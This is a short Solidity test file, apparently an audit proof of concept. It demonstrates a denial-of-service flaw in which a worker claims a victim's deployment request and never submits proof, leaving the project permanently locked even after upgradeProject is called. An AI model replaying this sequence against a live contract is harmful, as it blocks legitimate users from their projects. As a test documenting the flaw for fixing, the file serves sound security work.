// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address worker = address(0xCAFE);
        bytes32 pid = bytes32(uint256(1));

        // Before: legitimate deployment request succeeds
        vm.prank(victim);
        bool okBefore = _probe(
            "deployRequest",
            address(blueprint),
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid, "proposal1", "server"
            )
        );
        assertTrue(okBefore, "before probe failed");

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(victim);

        // Worker picks up the request and never submits proof
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);

        // Victim calls upgradeProject to try to reset the lock
        vm.prank(victim);
        blueprint.upgradeProject(pid);

        // After: fresh deployment request on same project still reverts
        vm.prank(victim);
        bool okAfter = _probe(
            "deployRequest",
            address(blueprint),
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid, "proposal2", "server"
            )
        );
        assertFalse(okAfter, "DoS bypassed via upgradeProject");
    }
}
